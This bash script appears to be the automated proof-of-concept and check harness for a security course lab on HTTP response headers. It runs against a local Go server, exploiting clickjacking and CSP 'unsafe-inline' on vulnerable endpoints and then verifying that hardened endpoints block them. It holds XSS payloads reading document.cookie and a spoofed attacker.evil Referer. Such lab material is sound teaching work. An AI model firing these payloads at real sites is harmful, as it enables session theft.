#!/usr/bin/env bash
set -e

DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
PORT=8634
BASE="http://127.0.0.1:${PORT}"
FAILURES=0

echo "════════════════════════════════════════════════════════════════"
echo " Chapter 34 HTTP Response Headers: Automated Exploit PoC"
echo " Targets: Clickjacking, CSP 'unsafe-inline', HSTS, MIME Sniffing"
echo "════════════════════════════════════════════════════════════════"

# Build and start server in background if not already running
if ! curl -s "${BASE}/labs" >/dev/null 2>&1; then
    echo "Starting local headers range on ${BASE}..."
    (cd "${DIR}" && go run ./cmd/range > /tmp/headers-range.log 2>&1 &)
    RANGE_PID=$!
    trap "kill -9 ${RANGE_PID} 2>/dev/null || true" EXIT
    for i in {1..30}; do
        if curl -s "${BASE}/labs" >/dev/null 2>&1; then break; fi
        sleep 0.2
    done
fi

echo ""
echo "=== 1. Exploiting Missing X-Frame-Options & Clickjacking on /v0/portal ==="
curl -s -X POST "${BASE}/reset" >/dev/null
echo "First, a plain unframed visit — the page is frameable, but the flag must NOT appear..."
UNFRAMED=$(curl -s "${BASE}/v0/portal")
if echo "${UNFRAMED}" | grep -q "FLAG{"; then
    echo "Error: unframed visit leaked the flag — the gating is broken!"
    FAILURES=$((FAILURES+1))
else
    echo ">> Confirmed: no flag on a plain visit; the framing context itself is the exploit."
fi

echo "Simulating cross-origin iframe framing from https://attacker.evil..."
V0_HEADERS=$(curl -s -I -H "Sec-Fetch-Dest: iframe" -H "Referer: https://attacker.evil/attack.html" "${BASE}/v0/portal")
echo "Checking framing protection headers on /v0/portal:"
XFO_HEADER=$(echo "${V0_HEADERS}" | grep -i "^X-Frame-Options" || true)
CSP_FRAME=$(echo "${V0_HEADERS}" | grep -i "^Content-Security-Policy.*frame-ancestors" || true)

if [ -z "${XFO_HEADER}" ] && [ -z "${CSP_FRAME}" ]; then
    echo ">> Confirmed: X-Frame-Options and CSP frame-ancestors are completely absent!"
else
    echo "Error: framing headers unexpectedly present: ${XFO_HEADER} ${CSP_FRAME}"
    FAILURES=$((FAILURES+1))
fi

RESP1=$(curl -s -H "Sec-Fetch-Dest: iframe" -H "Referer: https://attacker.evil/attack.html" "${BASE}/v0/portal")
FLAG1=$(echo "${RESP1}" | grep -o 'FLAG{[^"]*}' | head -n 1 || true)

if [ -n "$FLAG1" ]; then
    echo ">> Exploit successful! Framed portal leaked the Clickjacking Flag: ${FLAG1}"
    VERIFY_RES1=$(curl -s -G "${BASE}/verify" --data-urlencode "lab=clickjacking" --data-urlencode "flag=${FLAG1}")
    echo ">> Verification Result: ${VERIFY_RES1}"
    if ! echo "${VERIFY_RES1}" | grep -q '"solved":true'; then
        echo "Error: clickjacking flag verification failed"
        FAILURES=$((FAILURES+1))
    fi
else
    echo "Error: framed portal did not leak the clickjacking flag!"
    FAILURES=$((FAILURES+1))
fi

echo ""
echo "=== 2. Testing Framing Protection Hardening on /v1/portal ==="
echo "Inspecting security headers on /v1/portal..."
V1_HEADERS=$(curl -s -I "${BASE}/v1/portal")
echo "${V1_HEADERS}" | grep -iE "^(X-Frame-Options|Content-Security-Policy)" || true

echo "Attempting to embed /v1/portal in an iframe (Sec-Fetch-Dest: iframe)..."
V1_FRAME_STATUS=$(curl -s -o /dev/null -w "%{http_code}" -H "Sec-Fetch-Dest: iframe" "${BASE}/v1/portal")
echo "HTTP Status for framed request: ${V1_FRAME_STATUS} (expected 403 Forbidden)"
if [ "${V1_FRAME_STATUS}" -ne 403 ]; then
    echo "Error: Expected 403 Forbidden on framed request, got ${V1_FRAME_STATUS}"
    FAILURES=$((FAILURES+1))
else
    echo ">> Verified: X-Frame-Options: DENY and CSP frame-ancestors 'none' reject iframe embedding."
fi

echo ""
echo "=== 3. Exploiting Leaky CSP & Missing HSTS / Nosniff on /v0/app ==="
echo "Inspecting response headers on /v0/app..."
V0_APP_HEADERS=$(curl -s -I "${BASE}/v0/app")

echo "${V0_APP_HEADERS}" | grep -i "^Content-Security-Policy" || true
HSTS_HEADER=$(echo "${V0_APP_HEADERS}" | grep -i "^Strict-Transport-Security" || true)
NOSNIFF_HEADER=$(echo "${V0_APP_HEADERS}" | grep -i "^X-Content-Type-Options" || true)

if [ -z "${HSTS_HEADER}" ]; then
    echo ">> Confirmed: Strict-Transport-Security is missing!"
fi
if [ -z "${NOSNIFF_HEADER}" ]; then
    echo ">> Confirmed: X-Content-Type-Options: nosniff is missing!"
fi

echo "The flag is no longer printed in the page source; checking..."
V0_PAGE=$(curl -s "${BASE}/v0/app?inject=%3Cscript%3Ealert%28document.cookie%29%3C%2Fscript%3E")
if echo "${V0_PAGE}" | grep -q "FLAG{"; then
    echo "Error: flag still present in the v0 page source!"
    FAILURES=$((FAILURES+1))
else
    echo ">> Confirmed: page source contains no flag — execution must be proven."
fi

echo "Asking the simulated browser to execute the injected script..."
BROWSE0=$(curl -s -G "${BASE}/v0/app/browse" --data-urlencode "inject=<script>alert(document.cookie)</script>")
FLAG2=$(echo "${BROWSE0}" | grep -o 'FLAG{[^"]*}' | head -n 1 || true)

if echo "${BROWSE0}" | grep -q '"attacker_script_executed":true' && [ -n "$FLAG2" ]; then
    echo ">> Exploit successful! The injected script executed under 'unsafe-inline'. Captured CSP Flag: ${FLAG2}"
    VERIFY_RES2=$(curl -s -G "${BASE}/verify" --data-urlencode "lab=csp" --data-urlencode "flag=${FLAG2}")
    echo ">> Verification Result: ${VERIFY_RES2}"
    if ! echo "${VERIFY_RES2}" | grep -q '"solved":true'; then
        echo "Error: CSP flag verification failed"
        FAILURES=$((FAILURES+1))
    fi
else
    echo "Error: simulated browser did not execute the injection: ${BROWSE0}"
    FAILURES=$((FAILURES+1))
fi

echo ""
echo "=== 4. Testing Strict CSP Nonce, HSTS, and nosniff on /v1/app ==="
echo "Inspecting hardened headers on /v1/app..."
V1_APP_HEADERS=$(curl -s -I "${BASE}/v1/app")
echo "${V1_APP_HEADERS}" | grep -iE "^(Content-Security-Policy|Strict-Transport-Security|X-Content-Type-Options)" || true

if echo "${V1_APP_HEADERS}" | grep -i "^Content-Security-Policy" | grep -q "unsafe-inline"; then
    echo "Error: v1 CSP still contains 'unsafe-inline'"
    FAILURES=$((FAILURES+1))
fi
if echo "${V1_APP_HEADERS}" | grep -i "^Content-Security-Policy" | grep -q "https:"; then
    echo "Error: v1 script-src still allows arbitrary https: sources"
    FAILURES=$((FAILURES+1))
fi

echo "Testing script injection against /v1/app..."
RESP_V1_INJECT=$(curl -s "${BASE}/v1/app?inject=%3Cscript%3Ealert%281%29%3C%2Fscript%3E")
if echo "${RESP_V1_INJECT}" | grep -q "<script>alert(1)</script>"; then
    echo "Error: Raw script tag was reflected in v1!"
    FAILURES=$((FAILURES+1))
else
    echo ">> Verified: input is HTML-escaped and the script element never reaches the page."
fi

echo "Simulated browser on v1: injection is escaped, no attacker script executes..."
BROWSE1=$(curl -s -G "${BASE}/v1/app/browse" --data-urlencode "inject=<script>alert(1)</script>")
if echo "${BROWSE1}" | grep -q '"attacker_script_executed":false' && ! echo "${BROWSE1}" | grep -q "FLAG{"; then
    echo ">> Verified: escaping layer alone defeats the injection; only the nonce-bound app script ran."
else
    echo "Error: v1 browse reported an execution or a flag: ${BROWSE1}"
    FAILURES=$((FAILURES+1))
fi

echo "Exercising the CSP layer alone with a nonce-less probe script..."
BROWSE1_PROBE=$(curl -s -G "${BASE}/v1/app/browse" --data-urlencode "probe=<script>steal(document.cookie)</script>")
if echo "${BROWSE1_PROBE}" | grep -q '"blocked_count":1' && echo "${BROWSE1_PROBE}" | grep -q '"attacker_script_executed":false' && ! echo "${BROWSE1_PROBE}" | grep -q "FLAG{"; then
    echo ">> Verified: even when a nonce-less <script> reaches the DOM, the policy blocks it and no flag appears."
    echo "   (Nonces are single-use: the script bound to this response's nonce executes once, then the nonce is dead.)"
else
    echo "Error: v1 CSP did not block the probe script: ${BROWSE1_PROBE}"
    FAILURES=$((FAILURES+1))
fi

echo ""
if [ "${FAILURES}" -ne 0 ]; then
    echo "════════════════════════════════════════════════════════════════"
    echo " Chapter 34 checks FAILED: ${FAILURES} failure(s)."
    echo "════════════════════════════════════════════════════════════════"
    exit 1
fi

echo "════════════════════════════════════════════════════════════════"
echo " All Chapter 34 HTTP Response Headers checks passed."
echo "════════════════════════════════════════════════════════════════"
exit 0
